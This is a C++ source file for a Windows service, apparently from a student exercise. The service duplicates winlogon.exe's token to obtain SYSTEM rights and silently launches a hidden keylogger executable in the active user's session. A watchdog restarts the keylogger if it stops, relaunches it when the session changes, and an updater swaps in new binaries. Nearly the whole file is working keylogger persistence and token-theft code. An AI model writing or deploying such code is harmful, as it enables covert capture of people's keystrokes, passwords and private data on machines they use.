#include "ServiceRuntime.hpp"

// Globals
SERVICE_STATUS_HANDLE gStatusHandle = nullptr;
SERVICE_STATUS gStatus{};
HANDLE gStopEvent = nullptr;
HANDLE gSystemToken = nullptr;
DWORD gTaskProcessID = 0;
DWORD taskProcessID = 0;

// Forward declskServiceName
void WINAPI ServiceMain(DWORD argc, LPWSTR *argv);
void WINAPI ServiceCtrlHandler(DWORD ctrl);
HANDLE GetSystemToken();
void StopTaskProcess(DWORD pid);
void RunTaskExecutable();

void ReportServiceStatus(DWORD state, DWORD win32ExitCode = NO_ERROR, DWORD waitHint = 0)
{
    gStatus.dwCurrentState = state;
    gStatus.dwWin32ExitCode = win32ExitCode;
    gStatus.dwWaitHint = waitHint;
    gStatus.dwCheckPoint =
        (state == SERVICE_RUNNING || state == SERVICE_STOPPED) ? 0 : gStatus.dwCheckPoint + 1;

    SetServiceStatus(gStatusHandle, &gStatus);
}

void WINAPI ServiceCtrlHandler(DWORD ctrl)
{
    if (ctrl == SERVICE_CONTROL_STOP || ctrl == SERVICE_CONTROL_SHUTDOWN)
    {
        ReportServiceStatus(SERVICE_STOP_PENDING);

        // Kill the keylogger if it is running
        if (gTaskProcessID != 0)
        {
            StopTaskProcess(gTaskProcessID);
            gTaskProcessID = 0;
        }

        // Signal the main loop to exit
        if (gStopEvent)
            SetEvent(gStopEvent);
    }
}

bool InitializeService()
{
    std::ofstream log("Z:\\service_version.log", std::ios::app);
    if (!log)
    {
        std::cerr << "Failed to open log file\n";
        return false;
    }

    log << "Service started, version: 0.0.0\n";
    log.flush();

    gStatusHandle = RegisterServiceCtrlHandler(kServiceName, ServiceCtrlHandler);
    if (!gStatusHandle)
        return false;

    gStatus.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    gStatus.dwControlsAccepted = SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN;
    gStatus.dwCurrentState = SERVICE_START_PENDING;
    ReportServiceStatus(SERVICE_START_PENDING);

    gStopEvent = CreateEvent(nullptr, true, false, nullptr);
    if (!gStopEvent)
    {
        ReportServiceStatus(SERVICE_STOPPED);
        return false;
    }

    ReportServiceStatus(SERVICE_RUNNING);
    return true;
}

void StopServiceAndKeylogger()
{
    // Signal service to stop
    if (gStopEvent)
    {
        SetEvent(gStopEvent);
    }

    // Stop the keylogger if it's running
    if (gTaskProcessID != 0)
    {
        std::wcerr << L"Stopping keylogger process...\n";
        StopTaskProcess(gTaskProcessID); // your function to terminate by PID
        gTaskProcessID = 0;              // reset PID
    }
}

bool LaunchUpdaterIfNewVersionExists()
{
    const wchar_t *oldVersionPath = L"Z:\\svc.exe";
    const wchar_t *newVersionPath = L"Z:\\svc_new.exe";

    if (!std::filesystem::exists(newVersionPath))
        return false; // nothing to update

    try
    {
        // Prepare command line for updater
        wchar_t cmdLine[1024];
        swprintf(cmdLine, 1024, L"Z:\\svc_updater.exe %s %s %s",
                 kServiceName, oldVersionPath, newVersionPath);

        STARTUPINFOW si{};
        PROCESS_INFORMATION pi{};
        si.cb = sizeof(si);

        if (!CreateProcessW(nullptr, cmdLine, nullptr, nullptr, FALSE, 0, nullptr, nullptr, &si, &pi))
        {
            DWORD err = GetLastError();
            std::wcerr << L"Failed to launch updater: " << err << L"\n";
            return false;
        }
        else
        {
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);

            // Stop service and keylogger so updater can safely replace the binary
            StopServiceAndKeylogger();
            return true;
        }
    }
    catch (const std::filesystem::filesystem_error &e)
    {
        std::wcerr << L"Failed to launch updater: " << e.what() << L"\n";
    }
    return false;
}

void WatchdogKeylogger()
{
    bool restartNeeded = false;

    if (gTaskProcessID != 0)
    {
        HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, gTaskProcessID);
        if (hProcess)
        {
            DWORD exitCode = 0;
            if (GetExitCodeProcess(hProcess, &exitCode))
            {
                if (exitCode != STILL_ACTIVE)
                    restartNeeded = true; // keylogger crashed
            }
            CloseHandle(hProcess);
        }
        else
        {
            // Cannot open handle → assume dead
            restartNeeded = true;
        }
    }
    else
    {
        // Keylogger never started
        restartNeeded = true;
    }

    if (restartNeeded)
    {
        std::wcerr << L"Keylogger not running, starting/restarting...\n";
        gTaskProcessID = 0;
        RunTaskExecutable(); // your existing function to start keylogger
    }
}

void AdjustTokenAndRestartTaskIfSessionChanged(DWORD &oldSessionId)
{
    if (!gSystemToken)
    {
        std::wcerr << L"Failed to get SYSTEM token.\n";
        std::wcerr << L"Can't start the task process.\n";
        return;
    }

    DWORD currentSessionId = WTSGetActiveConsoleSessionId();
    bool sessionChanged = (oldSessionId != currentSessionId && gTaskProcessID);

    if (sessionChanged || !gTaskProcessID)
    {
        // Stop current keylogger if running
        if (gTaskProcessID)
        {
            StopTaskProcess(gTaskProcessID);
            gTaskProcessID = 0;
            oldSessionId = currentSessionId;
        }

        // Retry updating the token's session ID up to 3 times
        for (int i = 0; i < 3; ++i)
        {
            if (!SetTokenInformation(gSystemToken, TokenSessionId, &currentSessionId, sizeof(DWORD)))
            {
                DWORD err = GetLastError();
                std::wcerr << L"Failed to set session ID on token (error "
                           << err << L"): " << Tinky::FormatErrorMessage(err) << L"\n";

                // Reacquire SYSTEM token
                CloseHandle(gSystemToken);
                gSystemToken = GetSystemToken();
            }
        }

        // Start the keylogger for the new session
        RunTaskExecutable();
    }
}

void ServiceMainLoop()
{
    gSystemToken = GetSystemToken();
    DWORD oldSessionId = WTSGetActiveConsoleSessionId();

    while (WaitForSingleObject(gStopEvent, 0) != WAIT_OBJECT_0)
    {
        // Step 1: Check for new version and launch updater if needed
        if (LaunchUpdaterIfNewVersionExists())
            break;

        // Step 2: Watchdog to ensure keylogger is running
        WatchdogKeylogger();

        // Step 3: Adjust SYSTEM token and restart keylogger if session changed
        AdjustTokenAndRestartTaskIfSessionChanged(oldSessionId);

        // Sleep a little to avoid busy-waiting
        std::this_thread::sleep_for(std::chrono::seconds(5));
    }
}

void WINAPI ServiceMain(DWORD argc, LPWSTR *argv)
{
    (void)argc;
    (void)argv;

    if (!InitializeService())
        return;

    ServiceMainLoop();

    ReportServiceStatus(SERVICE_STOPPED);
}

HANDLE GetSystemToken(void)
{
    DWORD winlogonPID = 0;

    // Step 1: Take a snapshot of all processes
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE)
    {
        std::cerr << "Cannot take process snapshot.\n";
        return nullptr;
    }

    PROCESSENTRY32W pe{};
    pe.dwSize = sizeof(pe);

    if (Process32FirstW(hSnapshot, &pe))
    {
        do
        {
            if (_wcsicmp(pe.szExeFile, L"winlogon.exe") == 0)
            {
                winlogonPID = pe.th32ProcessID;
                break;
            }
        } while (Process32NextW(hSnapshot, &pe));
    }
    CloseHandle(hSnapshot);

    if (winlogonPID == 0)
    {
        std::cerr << "winlogon.exe not found.\n";
        return nullptr;
    }

    // Step 2: Open winlogon.exe process
    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, winlogonPID);
    if (!hProcess)
    {
        std::cerr << "Failed to open winlogon.exe.\n";
        return nullptr;
    }

    // Step 3: Open its token
    HANDLE hToken = nullptr;
    if (!OpenProcessToken(hProcess, TOKEN_DUPLICATE, &hToken))
    {
        std::cerr << "Failed to get SYSTEM token.\n";
        CloseHandle(hProcess);
        return nullptr;
    }
    CloseHandle(hProcess); // done with process handle

    // Step 4: Duplicate the token for use
    HANDLE hDupToken = nullptr;
    if (!DuplicateTokenEx(hToken, MAXIMUM_ALLOWED, nullptr,
                          SecurityImpersonation, TokenPrimary, &hDupToken))
    {
        std::cerr << "Failed to duplicate token.\n";
        CloseHandle(hToken);
        return nullptr;
    }

    CloseHandle(hToken); // done with original token
    std::cout << "Successfully obtained SYSTEM token.\n";
    return hDupToken; // caller must CloseHandle
}

void StopTaskProcess(DWORD pid)
{
    HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
    if (hProcess)
    {
        TerminateProcess(hProcess, 0);
        CloseHandle(hProcess);
        std::cout << "Task process with PID " << pid << " terminated.\n";
    }
    else
    {
        std::cerr << "Failed to open task process with PID " << pid << " for termination.\n";
    }
}

// Launch a task executable
void RunTaskExecutable()
{
    STARTUPINFOW si{};
    PROCESS_INFORMATION pi{};
    si.cb = sizeof(si);

    if (!CreateProcessAsUser(
            gSystemToken, // SYSTEM token
            L"Z:\\winkey.exe", // winkey executable path
            // L"Z:\\keylogger.exe", // Keylogger executable path
            NULL,                        // Command line args
            NULL,                        // Process security attributes
            NULL,                        // Thread security attributes
            false,                       // Inherit handles
            CREATE_NO_WINDOW,            // Creation flags
            NULL,                        // Environment
            NULL,                        // Current directory
            &si,                         // Startup information
            &pi))
    { // Process information
        DWORD err = GetLastError();
        std::wcerr << L"CreateProcessAsUser failed (" << err << L"): " << Tinky::FormatErrorMessage(err) << L"\n";
        return;
    }
    else
    {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }

    // Save PID and close handles safely
    gTaskProcessID = pi.dwProcessId;

    std::wcout << "Task process started successfully with PID: " << gTaskProcessID << "\n";
    return;
}